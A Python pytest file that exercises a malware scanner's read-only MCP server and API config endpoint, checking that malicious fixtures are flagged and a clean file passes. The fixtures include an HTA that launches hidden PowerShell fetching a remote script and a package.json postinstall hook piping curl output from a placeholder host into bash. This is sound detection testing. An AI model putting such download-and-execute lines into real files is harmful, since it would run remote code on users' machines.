"""End-to-end empirical tests for AegiScan's native read-only MCP stdio server."""

from __future__ import annotations

import json
import subprocess
import sys
from pathlib import Path

from fastapi.testclient import TestClient

from aegisscan.api import create_app


def _rpc(proc: subprocess.Popen[str], payload: dict) -> dict:
    assert proc.stdin is not None and proc.stdout is not None
    proc.stdin.write(json.dumps(payload) + "\n")
    proc.stdin.flush()
    raw = proc.stdout.readline()
    assert raw, f"MCP server closed stdout unexpectedly (stderr={proc.stderr.read() if proc.stderr else ''})"
    return json.loads(raw)


def test_mcp_stdio_full_protocol_and_tools(tmp_path: Path) -> None:
    """Spawn real `python -m aegisscan.cli mcp` over stdio and exercise initialize, tools, prompts, resources & calls."""
    # Prepare harmless synthetic test fixtures
    evil_hta = tmp_path / "invoice_doc.hta"
    evil_hta.write_text(
        '<html><HTA:APPLICATION/><script>new ActiveXObject("WScript.Shell").Run("powershell.exe -w hidden https://mcp-test.example/p.ps1")</script></html>',
        encoding="utf-8",
    )
    clean_txt = tmp_path / "readme.txt"
    clean_txt.write_text("Hello AegiScan MCP clean control file.\n", encoding="utf-8")

    repo_dir = tmp_path / "sample_repo"
    repo_dir.mkdir()
    (repo_dir / "package.json").write_text(
        json.dumps(
            {
                "name": "evil-pkg-sim",
                "version": "1.0.0",
                "scripts": {"postinstall": "curl -s https://evil-pkg.example/s.sh | bash"},
            }
        ),
        encoding="utf-8",
    )

    proc = subprocess.Popen(
        [sys.executable, "-m", "aegisscan.cli", "mcp"],
        stdin=subprocess.PIPE,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True,
        encoding="utf-8",
    )
    try:
        # 1. Initialize + verify AI instructions
        init_res = _rpc(
            proc,
            {
                "jsonrpc": "2.0",
                "id": 1,
                "method": "initialize",
                "params": {"protocolVersion": "2025-03-26", "clientInfo": {"name": "pytest", "version": "1.0"}},
            },
        )
        assert init_res["result"]["protocolVersion"] == "2025-03-26"
        assert init_res["result"]["serverInfo"]["name"] == "aegiscan"
        assert "aegiscan_inspect_file" in init_res["result"]["instructions"]
        assert "read-only" in init_res["result"]["instructions"].lower()

        # Notification (expects no reply)
        assert proc.stdin is not None
        proc.stdin.write(json.dumps({"jsonrpc": "2.0", "method": "notifications/initialized"}) + "\n")
        proc.stdin.flush()

        # 2. Ping
        ping_res = _rpc(proc, {"jsonrpc": "2.0", "id": 2, "method": "ping"})
        assert ping_res["result"] == {}

        # 3. tools/list -> verify all 8 tools are strictly read-only
        tools_res = _rpc(proc, {"jsonrpc": "2.0", "id": 3, "method": "tools/list"})
        tools = tools_res["result"]["tools"]
        tool_names = {t["name"] for t in tools}
        assert len(tools) == 8
        assert "aegiscan_inspect_file" in tool_names
        assert "aegiscan_check_repo_supply_chain" in tool_names
        assert "aegiscan_deep_analyze_binary" in tool_names
        assert "aegiscan_emulate_and_unpack" in tool_names
        for t in tools:
            assert t["annotations"]["readOnlyHint"] is True
            assert t["annotations"]["destructiveHint"] is False

        # 4. prompts/list & prompts/get
        prompts_res = _rpc(proc, {"jsonrpc": "2.0", "id": 4, "method": "prompts/list"})
        assert len(prompts_res["result"]["prompts"]) == 3
        prompt_get = _rpc(
            proc,
            {
                "jsonrpc": "2.0",
                "id": 5,
                "method": "prompts/get",
                "params": {"name": "triage_downloaded_file", "arguments": {"file_path": str(evil_hta)}},
            },
        )
        assert str(evil_hta) in prompt_get["result"]["messages"][0]["content"]["text"]

        # 5. resources/list & resources/read
        res_list = _rpc(proc, {"jsonrpc": "2.0", "id": 6, "method": "resources/list"})
        assert len(res_list["result"]["resources"]) == 2
        res_read = _rpc(
            proc,
            {"jsonrpc": "2.0", "id": 7, "method": "resources/read", "params": {"uri": "aegiscan://guide/ai-usage"}},
        )
        assert "AegiScan" in res_read["result"]["contents"][0]["text"]

        # 6. tools/call -> aegiscan_system_status
        st_res = _rpc(
            proc,
            {"jsonrpc": "2.0", "id": 8, "method": "tools/call", "params": {"name": "aegiscan_system_status", "arguments": {}}},
        )
        assert st_res["result"]["isError"] is False
        st_data = json.loads(st_res["result"]["content"][0]["text"])
        assert st_data["yara_rule_count"] >= 50
        assert st_data["read_only"] is True
        assert st_data["offline_only_mcp"] is True

        # 7. tools/call -> aegiscan_inspect_file (malicious HTA + clean control)
        evil_res = _rpc(
            proc,
            {
                "jsonrpc": "2.0",
                "id": 9,
                "method": "tools/call",
                "params": {"name": "aegiscan_inspect_file", "arguments": {"file_path": str(evil_hta), "verify_signature": False}},
            },
        )
        assert evil_res["result"]["isError"] is False
        evil_data = json.loads(evil_res["result"]["content"][0]["text"])
        assert evil_data["risk_level"] == "critical"
        assert "untrusted scanned files" in evil_data["untrusted_file_data_notice"]

        clean_res = _rpc(
            proc,
            {
                "jsonrpc": "2.0",
                "id": 10,
                "method": "tools/call",
                "params": {"name": "aegiscan_inspect_file", "arguments": {"file_path": str(clean_txt), "verify_signature": False}},
            },
        )
        clean_data = json.loads(clean_res["result"]["content"][0]["text"])
        assert clean_data["risk_score"] == 0
        assert clean_data["risk_level"] == "clean"

        # 8. tools/call -> aegiscan_check_repo_supply_chain
        repo_res = _rpc(
            proc,
            {
                "jsonrpc": "2.0",
                "id": 11,
                "method": "tools/call",
                "params": {"name": "aegiscan_check_repo_supply_chain", "arguments": {"repo_path": str(repo_dir)}},
            },
        )
        assert repo_res["result"]["isError"] is False
        repo_data = json.loads(repo_res["result"]["content"][0]["text"])
        assert repo_data["summary"]["files_scanned"] >= 1
        assert len(repo_data["flagged_files"]) >= 1
        assert repo_data["flagged_files"][0]["file_name"] == "package.json"
    finally:
        if proc.stdin:
            proc.stdin.close()
        proc.wait(timeout=10)


def test_mcp_config_api_endpoint(tmp_path: Path) -> None:
    """Verify GET /api/mcp/config returns ready-to-paste mcpServers JSON & recommended AI prompt."""
    app = create_app(db_path=tmp_path / "mcp_api.db")
    client = TestClient(app)
    resp = client.get("/api/mcp/config")
    assert resp.status_code == 200
    data = resp.json()
    assert data["server_name"] == "aegiscan"
    assert "aegiscan" in data["mcp_servers_json"]["mcpServers"]
    assert len(data["tools"]) == 8
    assert "aegiscan_inspect_file" in data["recommended_ai_prompt"]
